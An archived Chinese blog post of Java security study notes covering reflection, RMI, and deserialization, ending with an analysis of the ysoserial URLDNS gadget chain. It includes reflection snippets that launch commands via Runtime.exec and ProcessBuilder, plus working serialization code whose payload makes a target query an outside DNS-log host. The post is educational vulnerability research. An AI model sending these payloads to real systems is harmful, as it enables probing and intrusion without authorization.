---
title: JAVA安全笔记(持续更新中)
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2023/01/30/java%E5%AE%89%E5%85%A8%E7%AC%94%E8%AE%B0
published_at: '2023-01-30'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 拼搏百天，我要当Java高手！ 下面的笔记来自于对于p神的Java安全漫谈的学习，同时参考了很多年没更新的hu…
license: 版权归原作者所有
content_hash: sha256:5eadb99cbdc5b457107750a7037557487803b2bf2f9a8ee0957b1caf9b93e3dd
---

> **原文标题**：JAVA安全笔记(持续更新中)
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2023/01/30/java%E5%AE%89%E5%85%A8%E7%AC%94%E8%AE%B0>
> **发布日期**：2023-01-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

拼搏百天，我要当Java高手！

下面的笔记来自于对于p神的Java安全漫谈的学习，同时参考了很多年没更新的huamang哥哥的博客。

# 反射

Java 中的反射（Reflection）是一种在运行时动态地访问、检查、修改类及其成员（如字段、方法、构造器等）的机制。通过反射，Java 程序能够在运行时获得类的信息（如类的名称、方法、字段类型等），并且可以在运行时修改类的结构，调用类的方法，甚至实例化对象。

Java 的反射 API 提供了一系列的类和接口来操作 Class 对象。主要的类包括：

- **`java.lang.Class`**：表示类的对象。提供了方法来获取类的字段、方法、构造函数等。
- **`java.lang.reflect.Field`**：表示类的字段（属性）。提供了访问和修改字段的能力。
- **`java.lang.reflect.Method`**：表示类的方法。提供了调用方法的能力。
- **`java.lang.reflect.Constructor`**：表示类的构造函数。提供了创建对象的能力。

一般来说，反射的工作流程是：获取Class对象=>获取成员信息(通过Class获取字段、方法、构造函数等)=>操作成员(读取或者修改值、调用方法、创建对象等)

## 基本操作

### 获取对象

一共有三种方法获取对象：

- 通过类的字面量：`Class<?> clazz = String.class;`
- 通过对象实例：`String str = "Hello"; Class<?> clazz = str.getClass();`
- 通过 `Class.forName()`方法`：Class<?> clazz = Class.forName("java.lang.String");`

三种方法有什么差别呢？

对于第一种方法，即通过类的字面量获取对象是需要你编译时已知类(比如String类)，可以直接使用 `.class` 语法获取 `Class` 对象。

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) {
        Class<?> clazz = Test.class;
        System.out.println("Class obtained using .class: " + clazz.getName());

        Class<?> clazz2 = String.class;
        System.out.println("Class obtained using .class: " + clazz2.getName());
    }
}

class Test {

}
```

![](./images/01.webp)

这里我用了两种方法获取Class，第一种是这个代码里定义的Test类，第二种是默认有的String类，对于这种我们已经加载了的类，只需要直接使用.class即可获取Class。

而对于第二种情况，我们需要已经有一个对象实例，才能使用.getClass()获取他的Class

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) {
        String str = "Hello, World!";
        Class<?> clazz = str.getClass();
        System.out.println("Class obtained using getClass(): " + clazz.getName());

        Test a = new Test();
        Class<?> clazz2 = a.getClass();
        System.out.println("Class obtained using getClass(): " + clazz2.getName());
    }
}

class Test {
}
```

![](./images/02.webp)

可以看到这里我同样用了两种方法获取，一种是用String str=xxx进行赋值(这个其实相当于特殊的String实例化过程)，另一种是把我们这里定义的Test类实例化之后获取的Class

第三种情况相对最简单，如果你知道某个类的名字，想获取到这个类，就可以直接使用 forName 来获取：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class<?> clazz = Class.forName("java.lang.String");
        System.out.println("Class obtained using Class.forName(): " + clazz.getName());
    }
}
```

![](./images/03.webp)

比如我们知道String的全名是java.lang.String，就可以用`Class.forName("java.lang.String")`获取这个Class，可以看到这种方法相对而言最简单，代价就是其他两种方法不需要throws Exception，而这种方法由于运行时可能找不到指定的类，所以必须抛出异常。

这种动态的执行方法也为我们安全人员提供了可乘之机，即使上下文中只有Integer类型的数字，我们也可以通过反射获取可以执行命令的Runtime类：`1.getClass().forName("java.lang.Runtime")`。(真好，没有这些动态的执行方式，我们安全人员就没饭吃了)

对于forName实际上有两个函数重载：

- `Class.forName(className)`
- `Class.forName(className, true, currentLoader`)

虽然二者本质上差不太多，但其实第一种用法只是第二种方法的一个封装，也就掩盖了不少的细节，默认情况下， forName 的第一个参数是类名；第⼆个参数表示是否初始化；第三个参数就是 ClassLoader(类的加载器)。是否初始化这个参数其实是告诉JVM是否执行”类初始化“，在 forName 的时候，构造函数并不会执行，而是执行类初始化，也就是会执行`static{}`静态块里面的内容。

这样说起来可能会有点抽象，这里讲讲Java的三种代码块：**静态初始化块（static block）**、**实例初始化块（instance initializer block）** 和 **构造方法（constructor）**，对于下面的代码，执行结果如下：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        new Test();
    }
}

class Test {
    public Test() {
        System.out.println("我是构造方法");
    }

    static {
        System.out.println("我是静态初始化块");
    }

    {
        System.out.println("我是实例初始块");
    }
}
```

![](./images/04.webp)

- 静态初始化块（`static {}`）在类被加载到 JVM 时执行，仅执行一次，只能访问静态成员，同时在任何对象创建之前执行。
- 实例初始化块（`{}`）每次创建对象时，在构造方法之前执行。
- 构造方法（`public ClassName() {}`）每次创建对象时，在实例初始化块之后执行。

而forName的这个参数就是控制静态初始化块的，可以看到它的优先级非常高，如果我们可以编写恶意类，就可以把恶意代码放在static{}里，然后用第二个参数直接对这个类进行调用，比如我们现在再改动一下代码看看执行结果：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class<?> clazz = Class.forName("chapter10.Test");
    }
}

class Test {
    public Test() {
        System.out.println("我是构造方法");
    }

    static {
        System.out.println("hacked by fushuling");
    }

    {
        System.out.println("我是实例初始块");
    }
}
```

![](./images/05.webp)

### 创建对象

我们可以使用反射动态创建对象，用法就是`Class<?> clazz = Class.forName("java.lang.String");
Object obj = clazz.getDeclaredConstructor().newInstance();`，主要就是获取Class之后进行一次`newInstance`

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class<?> clazz = Class.forName("chapter10.Test");
        Object obj = clazz.getDeclaredConstructor().newInstance();
    }
}

class Test {
    public Test() {
        System.out.println("我是构造方法");
    }

    static {
        System.out.println("hacked by fushuling");
    }

    {
        System.out.println("我是实例初始块");
    }
}
```

![](./images/06.webp)

可以看到我们把三个代码块都触发了，和之前直接new一个对象的执行结果差不多。

当然，比如对于一个Fushuling类，在我们获取Class后，我们也可以通过`Fushuling fushuling = (Fushuling) clazz.newInstance();`创建对象。

### 访问字段

主要的用法如下：

- clazz.getField(String name)：获取公有字段（包括继承的）
- clazz.getDeclaredField(String name)：获取本类中声明的字段（包括私有字段）
- field.setAccessible(true)：允许访问私有字段
- field.get(Object obj)：获取字段值
- field.set(Object obj, Object value)：设置字段值

代码示例如下：

```
package chapter10;

import java.lang.reflect.Field;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        // 1. 获取 Class 对象
        Class<?> clazz = Class.forName("chapter10.Fushuling");
        // 2. 实例化
        Fushuling fushuling = (Fushuling) clazz.newInstance();
        // === 访问公有字段 ===
        Field publicField = clazz.getField("publicName");
        System.out.println("Public Field Value: " + publicField.get(fushuling));
        publicField.set(fushuling, "yulate");
        System.out.println("Updated Public Field Value: " + publicField.get(fushuling));

        // === 访问私有字段 ===
        Field privateField = clazz.getDeclaredField("privateAge");
        privateField.setAccessible(true); // 允许访问私有字段
        System.out.println("Private Field Value: " + privateField.get(fushuling));
        privateField.set(fushuling, 25);
        System.out.println("Updated Private Field Value: " + privateField.get(fushuling));
    }
}

class Fushuling {
    public String publicName = "fushuling";
    private int privateAge = 20;
}
```

![](./images/07.webp)

### 调用方法

利用反射调用方法的流程大概是：

获取 `Class` => 获取目标 `Method` 对象（公有用 `getMethod`，私有用 `getDeclaredMethod`）=> 设置可访问（私有方法要 `setAccessible(true)`）=> 使用 `invoke()` 调用方法

- clazz.getMethod(String name, Class… parameterTypes)：获取 **公有方法**（包括继承的）（注意，这里第一个参数是方法名，后面的参数表示的是这个方法传入参数的类型，比如参数是String就是String.class）
- clazz.getDeclaredMethod(String name, Class… parameterTypes)：获取 **本类声明的方法**（包括私有方法）
- method.setAccessible(true)：允许访问私有方法
- method.invoke(Object obj, Object… args)：调用方法，第一个参数是对象，后面是传入方法的参数

非静态方法的调用例子：

```
package chapter10;

import java.lang.reflect.Method;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        // 1. 获取 Class 对象
        Class<?> clazz = Class.forName("chapter10.Fushuling");
        // 2. 实例化
        Fushuling fushuling = (Fushuling) clazz.newInstance();

        //调用公有方法 sayHello
        Method publicMethod = clazz.getMethod("sayHello", String.class);
        publicMethod.invoke(fushuling, "yulate");

        //调用私有方法 add
        Method privateMethod = clazz.getDeclaredMethod("add", int.class, int.class);
        privateMethod.setAccessible(true);  // 允许访问私有方法
        int result = (int) privateMethod.invoke(fushuling, 5, 7);
        System.out.println("Result of add: " + result);
    }
}

class Fushuling {
    public void sayHello(String name) {
        System.out.println("Hello, " + name);
    }

    private int add(int a, int b) {
        return a + b;
    }
}
```

![](./images/08.webp)

调用静态方法（这里我们就不需要实例化对象了，直接对类操作）：

```
package chapter10;

import java.lang.reflect.Method;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        //调用静态方法 echo
        Method staticMethod = Fushuling.class.getMethod("echo", String.class);
        String echoed = (String) staticMethod.invoke(null, "yulate好帅");
        System.out.println(echoed);  // Echo: Hi
    }
}

class Fushuling {
    public static String echo(String input) {
        return "Echo: " + input;
    }
}
```

![](./images/09.webp)

如果方法是静态方法，`invoke()` 的第一个参数可以传 `null`，毕竟这个时候我们也没有具体的对象。

这里你可能已经迫不及待，想通过反射执行命令了，你可能会按照上面的格式写出下面的代码：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.Runtime");
        clazz.getMethod("exec", String.class).invoke(clazz.newInstance(), "id");
    }
}
```

一运行就报错了：

![](./images/10.webp)

错因也写的很明显，就是这个Runtime 类的构造方法是私有的，这里涉及到单例模式的问题，在单例模式下一个类在整个应用中只能有一个实例，而且提供一个全局访问点，好处就是节省资源（只创建一次）并且方便全局管理，因此不允许外部随便 new 。

所以这里只能通过 Runtime.getRuntime() 来获取到 Runtime 对象然后才能invoke我们想要的exec函数：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
//        Class clazz = Class.forName("java.lang.Runtime");
//        clazz.getMethod("exec", String.class).invoke(clazz.newInstance(), "id");

        Class clazz = Class.forName("java.lang.Runtime");
        clazz.getMethod("exec", String.class).invoke(clazz.getMethod("getRuntime").invoke(clazz), "calc.exe");
    }
}
```

![](./images/11.webp)

我去！我电脑弹计算器了！

还原代码，其实就是：

```
package chapter10;

import java.lang.reflect.Method;

public class Java05_Reflect_Test_Expanded {
    public static void main(String[] args) throws Exception {
        // 1. 获取 Runtime 类的 Class 对象
        Class<?> runtimeClass = Class.forName("java.lang.Runtime");

        // 2. 获取 getRuntime() 方法对象（这是一个静态方法）
        Method getRuntimeMethod = runtimeClass.getMethod("getRuntime");

        // 3. 调用 getRuntime() 静态方法，获取 Runtime 实例
        Object runtimeInstance = getRuntimeMethod.invoke(null);  // 因为是静态方法，所以传 null

        // 4. 获取 exec(String command) 方法对象
        Method execMethod = runtimeClass.getMethod("exec", String.class);

        // 5. 调用 exec 方法，执行系统命令 "calc.exe"
        execMethod.invoke(runtimeInstance, "calc.exe");
    }
}
```

这里其实有两个问题：

- 如果一个类没有无参构造方法，也没有类似单例模式里的静态方法，我们怎样通过反射实例化该类呢？
- 如果一个方法或构造方法是私有方法，我们是否能执行它呢？

#### 问题一的解决办法

对于问题一，我们需要使用getConstructor，getConstructor 接收的参数是构造函数列表类型，因为构造函数也支持重载，所以必须用参数列表类型才能唯一确定一个构造函数。获取到构造函数后，我们再使用 newInstance 来执行，比如利用ProcessBuilder执行命令的例子：

```
Class clazz = Class.forName("java.lang.ProcessBuilder");
        ((ProcessBuilder) clazz.getConstructor(List.class).newInstance(Arrays.asList("calc.exe"))).start();
```

ProcessBuilder有两个构造函数：

- public ProcessBuilder(List<String> command)
- public ProcessBuilder(String… command)

上面的例子其实使用的是第一个例子，传入的是List.class，不过上面的payload使用了java的强制类型转换，如果目标没有这种语法，就还得上反射了：

```
Class clazz = Class.forName("java.lang.ProcessBuilder");
    clazz.getMethod("start").invoke(clazz.getConstructor(List.class).newInstance(Arrays.asList("calc.exe")));
```

先通过 getMethod(“start”) 获取到start方法，然后 invoke 执行， invoke 的第一个参数就是ProcessBuilder Object

```
package chapter10;

import java.util.Arrays;
import java.util.List;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.ProcessBuilder");
        clazz.getMethod("start").invoke(clazz.getConstructor(List.class).newInstance(Arrays.asList("calc.exe")));
    }
}
```

![](./images/12.webp)

如果想通过第二种构造函数实现RCE，这里就需要用到可变长参数了，用`...`表示参数可变，而由于编译时可变长参数其实会被编译成数组，所以String[]和String…其实没有什么差别，因此我们可以把payload改写成：

```
package chapter10;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.ProcessBuilder");
        ((ProcessBuilder) clazz.getConstructor(String[].class).newInstance(new String[][]{{"calc.exe"}})).start();
    }
}
```

![](./images/13.webp)

#### 问题二的解决办法

这里其实很容易想到，我们直接用setAccessible把之前不能访问的方法设置成可访问就行了

```
package chapter10;

import java.lang.reflect.Constructor;

public class Java05_Reflect_test {
    public static void main(String[] args) throws Exception {
        Class clazz = Class.forName("java.lang.Runtime");
        Constructor m = clazz.getDeclaredConstructor();
        m.setAccessible(true);
        clazz.getMethod("exec", String.class).invoke(m.newInstance(), "calc.exe");
    }
}
```

值得注意的是，这样的写法在 Java 9 之后默认会抛出报错：

```
Unable to make private java.lang.Runtime() accessible
```

看来官方也是有脑子的，都private了怎么还能让你随便访问，不过我们仍然可以在java 9中加 VM 参数：`--add-opens java.base/java.lang=ALL-UNNAMED` 来临时绕过，所以其实也没啥用。

# RMI

**RMI（Remote Method Invocation）** 是 Java 的一种机制，允许一个 Java 对象调用另一个 Java 虚拟机（JVM）上的对象的方法，就像本地调用一样。换句话说，它支持 **跨网络的对象方法调用**。

它的核心思想是让方法调用“穿越”JVM，实现分布式对象通信。

RMI的组件一般包括下面四种：

- **远程接口（Remote Interface）**：定义远程对象可调用的方法。
- **远程对象的实现类（Remote Object Implementation）**。
- **服务器（Server）**：注册远程对象到 RMI 注册中心。
- **客户端（Client）**：查找远程对象并调用其方法。

这里我们来分别实现这四个东西：

这里我们定义远程接口 `Hello.java，`该接口继承自 Remote，声明了一个远程方法 sayHello(String name)(注意：所有远程方法都必须声明抛出 RemoteException，和之前的forName一样)：

```
import java.rmi.Remote;
import java.rmi.RemoteException;

public interface Hello extends Remote {
    String sayHello(String name) throws RemoteException;
}
```

我们再实现远程接口 `HelloImpl.java`，这里我们继承 UnicastRemoteObject 并实现 Hello 接口，同时具体实现这个sayHello方法和构造方法：

```
import java.rmi.RemoteException;
import java.rmi.server.UnicastRemoteObject;

public class HelloImpl extends UnicastRemoteObject implements Hello {
    protected HelloImpl() throws RemoteException {
        super();
    }

    public String sayHello(String name) throws RemoteException {
        return "Hello " + name;
    }
}
```

服务器端 `Server.java`，作用主要是创建 RMI 注册表(使用默认端口 1099)，创建服务实现类的实例，将远程对象绑定到注册表中，使用名称 “HelloService”

```
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class Server {
    public static void main(String[] args) {
        try {
            HelloImpl obj = new HelloImpl();

            // 启动本地的 RMI 注册服务（1099 端口）
            LocateRegistry.createRegistry(1099);

            // 绑定远程对象
            Registry registry = LocateRegistry.getRegistry();
            registry.rebind("HelloService", obj);

            System.out.println("RMI start");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

最后客户端 `Client.java`的作用比较简单，连接到本地（localhost）的 RMI 注册表然后查找名为 “HelloService” 的远程对象，最后调用远程方法 sayHello，传入参数 “fushuling”

```
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class Client {
    public static void main(String[] args) {
        try {
            // 连接到服务器（默认本机）
            Registry registry = LocateRegistry.getRegistry("localhost");

            // 查找远程对象
            Hello stub = (Hello) registry.lookup("HelloService");

            // 调用远程方法
            String response = stub.sayHello("fushuling");
            System.out.println("Server response:" + response);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

接着在这个目录下进行编译：

```
javac -source 1.8 -target 1.8 -encoding UTF-8 *.java
```

然后先运行服务端：

```
java Server
```

再运行客户端：

```
java Client
```

![](./images/14.webp)

运行流程就是：运行 Server 类启动 RMI 服务=>运行 Client 类连接服务并调用远程方法=>服务器处理请求并返回结果=>客户端接收并显示结果

可以看到通过这种方式，我们就实现了在一个jvm中的对象调用另一个jvm中对象上的方法，有点像RPC，不过这里存在一个RMI Registry网关，他自己不会执行方法，但是RMI Server可以在上⾯注册一个Name到对象的绑定关系；RMI Client通过Name向RMI Registry查询，得到这个绑定关系，然后再连接RMI
Server；最后，远程方法实际上在RMI Server上调用。

可想而知，既然能远程调用恶意方法，就很容易促进恶意代码的执行，为我们安全人员提供更多饭碗。

![](./images/15.webp)

# 反序列化

大部分语言都存在反序列化，反序列化本身是为了在网络中传输对象而使用的，比如php或者java里的序列化方法，就可以把一个对象转化成一串二进制数据进行传输。

在 Java 的序列化过程中有一个很关键的方法 `writeObject` ，他用于自定义对象如何被写入（序列化）到字节流这个过程中，让我们在序列化流中可以插入一些自定义数据，进而在反序列化的时候能够使用 readObject 进行读取。

readObject 倾向于解决“反序列化时如何还原一个完整对象”这个问题，而PHP的 __wakeup 更倾向于解决“反序列化后如何初始化这个对象”的问题。事实上在PHP的反序列化过程中，一旦开始反序列化(调用unserialize)，开发者就没办法新增内容了，想参与只能在序列化之前改属性，而Java的反序列化很多时候需要开发者深入参与，因此我们可以直接使用 `writeObject` 向序列化流里写入数据，这一点与PHP是有很大的不同的。

下面是一个简单的Java反序列化的例子

```
package Unserialize;

import java.io.*;

public class EasyDemo {
    public static void main(String[] args) throws Exception {
        Person p = new Person("Fushuling");
        // 序列化
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("p.ser"));
        oos.writeObject(p);
        oos.close();

        // 反序列化
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("p.ser"));
        Person deserialized = (Person) ois.readObject();
        ois.close();

        System.out.println("✅ name: " + deserialized.name);
    }
}

class Person implements Serializable {
    private static final long serialVersionUID = 1L;

    String name;

    public Person(String name) {
        this.name = name;
    }

    private void writeObject(ObjectOutputStream out) throws IOException {
        System.out.println("🔒 writeObject 被调用");
        out.defaultWriteObject();
    }

    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        System.out.println("🔓 readObject 被调用");
        in.defaultReadObject();
    }
}
```

![](./images/16.webp)

在上面的代码中，我们首先创建对象并序列化，也就是

```
Person p = new Person("Fushuling");
ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("p.ser"));
oos.writeObject(p);
oos.close();
```

这里我们创建了一个 `Person` 实例，传入名字 `"Fushuling"`，创建文件输出流，指向 `p.ser` 文件（保存序列化后的字节），包装成 `ObjectOutputStream`，它支持 `.writeObject()`。这里oos.writeObject(p)会自动调用 `p` 的`writeObject()` 方法（如果定义了的话，也就是那个private void writeObject，否则就默认序列化字段），最后关闭了输出流。

接着进行反序列化对象

```
ObjectInputStream ois = new ObjectInputStream(new FileInputStream("p.ser"));
Person deserialized = (Person) ois.readObject();
ois.close();
```

具体而言，先打开 `p.ser` 文件，读取刚刚写入的对象，接着使用 `ObjectInputStream` 反序列化(`readObject()` 会返回一个 `Object`，所以要强制转成 `Person`)。ois.readObject()会判断这个对象的类（这里是 `Person`）有没有定义一个私有的 `readObject(ObjectInputStream)` 方法，有的话就会调用后再把对象返回。由于获得了一个完好的对象，所以我们在最后可以直接用deserialized.name输出他的name。

当然，即使我们没有实现`private void writeObject(...)` 和 `readObject(...)`，我们依然需要写这两行代码：

```
oos.writeObject(p);       // 写入对象
ois.readObject();         // 读取对象
```

他也会正常的进行序列化和反序列化，只是如果我们额外实现了这俩方法的话就可以增加额外逻辑了，比如我们在之前的代码的基础上稍微修改一下：

```
class Person implements Serializable {
    private static final long serialVersionUID = 1L;

    String name;

    public Person(String name) {
        this.name = name;
    }

    // 自定义序列化：写入原字段 + 额外逻辑
    private void writeObject(ObjectOutputStream out) throws IOException {
        System.out.println("🔒 writeObject 被调用");
        out.defaultWriteObject();  // 写入默认字段（如 name）

        long timestamp = System.currentTimeMillis();
        System.out.println("🕒 写入时间戳: " + timestamp);
        out.writeLong(timestamp);  // 写入一个额外的时间戳
    }

    // 自定义反序列化：读取原字段 + 额外逻辑
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        System.out.println("🔓 readObject 被调用");
        in.defaultReadObject();  // 恢复默认字段（如 name）

        long timestamp = in.readLong();
        System.out.println("🕒 反序列化时读取时间戳: " + timestamp); // 读取一个额外的时间戳
    }
}
```

![](./images/17.webp)

这里我们用 `writeObject()` 写入一个额外的时间戳，用来表示这个对象被序列化的时间；`readObject()` 在反序列化时把它读回来并打印出来，可以发现现在我们其实就改变了原始的序列化流，而这一点PHP是做不到的，也导致为什么Java的反序列化漏洞又多又严重，而PHP的反序列化漏洞某种意义上其实都不算是漏洞。

# URLDNS

**URLDNS** 是由 [ysoserial](https://github.com/frohoff/ysoserial) 提供的一种无依赖、无回显、无命令执行的 Java 反序列化 gadget 链（gadget链也就是利用链的的意思，有时候我们会进一步简称为gadget），其本质目的是触发 DNS 请求，用于验证目标是否存在反序列化漏洞。URLDNS完全由Java内置类构造，没有对第三方库的依赖，因此非常适合用来探测一个目标是否存在反序列化漏洞。

翻开ysoerial的源码：<https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java>，URLDNS的核心其实是下面的代码：

```
public class URLDNS implements ObjectPayload<Object> {

        public Object getObject(final String url) throws Exception {

                //Avoid DNS resolution during payload creation
                //Since the field <code>java.net.URL.handler</code> is transient, it will not be part of the serialized payload.
                URLStreamHandler handler = new SilentURLStreamHandler();

                HashMap ht = new HashMap(); // HashMap that will contain the URL
                URL u = new URL(null, url, handler); // URL to use as the Key
                ht.put(u, url); //The value can be anything that is Serializable, URL as the key is what triggers the DNS lookup.

                Reflections.setFieldValue(u, "hashCode", -1); // During the put above, the URL's hashCode is calculated and cached. This resets that so the next time hashCode is called a DNS lookup will be triggered.

                return ht;
        }

        public static void main(final String[] args) throws Exception {
                PayloadRunner.run(URLDNS.class, args);
        }

        /**
         * <p>This instance of URLStreamHandler is used to avoid any DNS resolution while creating the URL instance.
         * DNS resolution is used for vulnerability detection. It is important not to probe the given URL prior
         * using the serialized object.</p>
         *
         * <b>Potential false negative:</b>
         * <p>If the DNS name is resolved first from the tester computer, the targeted server might get a cache hit on the
         * second resolution.</p>
         */
        static class SilentURLStreamHandler extends URLStreamHandler {

                protected URLConnection openConnection(URL u) throws IOException {
                        return null;
                }

                protected synchronized InetAddress getHostAddress(URL u) {
                        return null;
                }
        }
}
```

核心就是构造一个 HashMap，其 key 是特制的 java.net.URL 对象，当反序列化该 HashMap 时，会自动调用 URL.hashCode()，而这个方法内部会触发 DNS 解析，从而向你控制的 DNS 服务器发起请求。当然getObject这个方法本身是不会触发DNS的，这只是构造了一个对象罢了，注解一下大概如下：

```
public Object getObject(final String url) throws Exception {

    // 1. 创建自定义 handler，防止构造阶段触发 DNS 请求
    URLStreamHandler handler = new SilentURLStreamHandler();

    // 2. 创建 HashMap 和 URL 对象
    HashMap ht = new HashMap(); // 生成一个HashMap对象
    URL u = new URL(null, url, handler); // 构造时如果没有 handler，会发起 DNS（但这里避免了）

    // 3. 放入 HashMap，key 是 URL 对象
    ht.put(u, url); // 会调用 URL.hashCode()，但不会触发 DNS，因为 handler 是空实现

    // 4. 清除 hashCode 缓存，防止下次不触发 DNS
    Reflections.setFieldValue(u, "hashCode", -1);

    return ht;
}
```

而当这个payload（也就是被反序列化后的对象）被发送给目标系统并进行触发的时候，比如下面的代码：

```
ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
Object obj = ois.readObject();
```

就会走我们之前说的Gadget触发漏洞。

为了便于理解，这里我直接给出能打通的代码（高版本会有麻烦，我这里使用的是[JDK 1.8](https://www.oracle.com/cn/java/technologies/javase/javase8-archive-downloads.html)，也就是java 8）：

序列化的代码

```
package URLDNS;

import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;

public class SerializeTest {
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static void main(String[] args) throws Exception {
        HashMap<URL, Integer> hashmap = new HashMap<URL, Integer>();
        URL url = new URL("http://18qmlt.dnslog.cn");
        Class<? extends URL> clazz = url.getClass();
        Field field = clazz.getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(url, 1234);
        hashmap.put(url, 1);
        field.set(url, -1);
        serialize(hashmap);
    }
}
```

反序列化代码：

```
package URLDNS;

import java.io.FileInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;

public class UnSerializeTest {
    public static Object unSerialize(String Filename) throws IOException , ClassNotFoundException{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void main(String[] args) throws IOException, ClassNotFoundException {
        unSerialize("ser.bin");
    }
}
```

运行序列化代码，可以看到在IDEA工作目录生成了一个ser.bin，这个就是序列化后的数据

![](./images/18.webp)

我手动把他copy到URLDNS目录去了，然后运行另一个反序列化代码，可以看到平台成功接收到请求：

![](./images/19.webp)

回到gadget，我们现在直奔HashMap的readObject（IDEA里全局搜索一下就搜得到）

```
@java.io.Serial
    private void readObject(ObjectInputStream s)
        throws IOException, ClassNotFoundException {

        ObjectInputStream.GetField fields = s.readFields();

        // Read loadFactor (ignore threshold)
        float lf = fields.get("loadFactor", 0.75f);
        if (lf <= 0 || Float.isNaN(lf))
            throw new InvalidObjectException("Illegal load factor: " + lf);

        lf = Math.min(Math.max(0.25f, lf), 4.0f);
        HashMap.UnsafeHolder.putLoadFactor(this, lf);

        reinitialize();

        s.readInt();                // Read and ignore number of buckets
        int mappings = s.readInt(); // Read number of mappings (size)
        if (mappings < 0) {
            throw new InvalidObjectException("Illegal mappings count: " + mappings);
        } else if (mappings == 0) {
            // use defaults
        } else if (mappings > 0) {
            float fc = (float)mappings / lf + 1.0f;
            int cap = ((fc < DEFAULT_INITIAL_CAPACITY) ?
                       DEFAULT_INITIAL_CAPACITY :
                       (fc >= MAXIMUM_CAPACITY) ?
                       MAXIMUM_CAPACITY :
                       tableSizeFor((int)fc));
            float ft = (float)cap * lf;
            threshold = ((cap < MAXIMUM_CAPACITY && ft < MAXIMUM_CAPACITY) ?
                         (int)ft : Integer.MAX_VALUE);

            // Check Map.Entry[].class since it's the nearest public type to
            // what we're actually creating.
            SharedSecrets.getJavaObjectInputStreamAccess().checkArray(s, Map.Entry[].class, cap);
            @SuppressWarnings({"rawtypes","unchecked"})
            Node<K,V>[] tab = (Node<K,V>[])new Node[cap];
            table = tab;

            // Read the keys and values, and put the mappings in the HashMap
            for (int i = 0; i < mappings; i++) {
                @SuppressWarnings("unchecked")
                    K key = (K) s.readObject();
                @SuppressWarnings("unchecked")
                    V value = (V) s.readObject();
                putVal(hash(key), key, value, false, false);
            }
        }
    }
```

![](./images/20.webp)

可以看到这里有一行`putVal(hash(key), key, value, false, false);`，这里的hash是一个关键方法，因为在ysoserial的注解里写道：

```
During the put above, the URL's hashCode is calculated and cached. This resets that so the next time hashCode is called a DNS lookup will be triggered.
```

翻译过来也就是：在上述 put 操作过程中，会计算并缓存 URL 的 hashCode。这会重置 hashCode，以便下次调用 hashCode 时触发 DNS 查找。

对着那个hash函数，按住ctrl然后鼠标左键点击，可以定位到这个hash函数：

![](./images/21.webp)

这里主要是调用了这个key.hashCode方法，但值得注意的是，hash方法是调用了我们传入的这个key对象的hashCode方法，而我们传入的key其实是`URL url = new URL("http://18qmlt.dnslog.cn");`，所以其实是一个java.net.URL对象，我们来搜一下他的hashCode：

![](./images/22.webp)

可以发现逻辑就是当hashCode的值为-1的时候执行一个`handler.hashCode(this)`，我们再搜一下这个handler：

![](./images/23.webp)

可以看到这东西是个`URLStreamHandler`类的对象，再搜一下这个对象的hashCode：

![](./images/24.webp)

这里有一行`InetAddress addr = getHostAddress(u);`，看名字也知道离我们的目标很近了，再来跟根这个`getHostAddress`：

![](./images/25.webp)

关键逻辑是`u.hostAddress = InetAddress.getByName(host)`，它可以根据主机名获取其IP地址，在⽹络上其实就是⼀次DNS查询，而这里就是我们的最终目标，实现一次URLDNS，这里我们就可以分析出来他的Gadget其实就是：

```
HashMap->readObject()
  =>HashMap->hash()
    =>URL->hashCode()
      =>URLStreamHandler->hashCode()
         =>URLStreamHandler->getHostAddress()
            =>InetAddress->getByName()
```

这里我们回到yso的构造对象的代码里，现在就好理解的多，它的代码是：

```
public Object getObject(final String url) throws Exception {

    URLStreamHandler handler = new SilentURLStreamHandler();
    HashMap ht = new HashMap();
    URL u = new URL(null, url, handler);
    ht.put(u, url);
    Reflections.setFieldValue(u, "hashCode", -1);

    return ht;
}
```

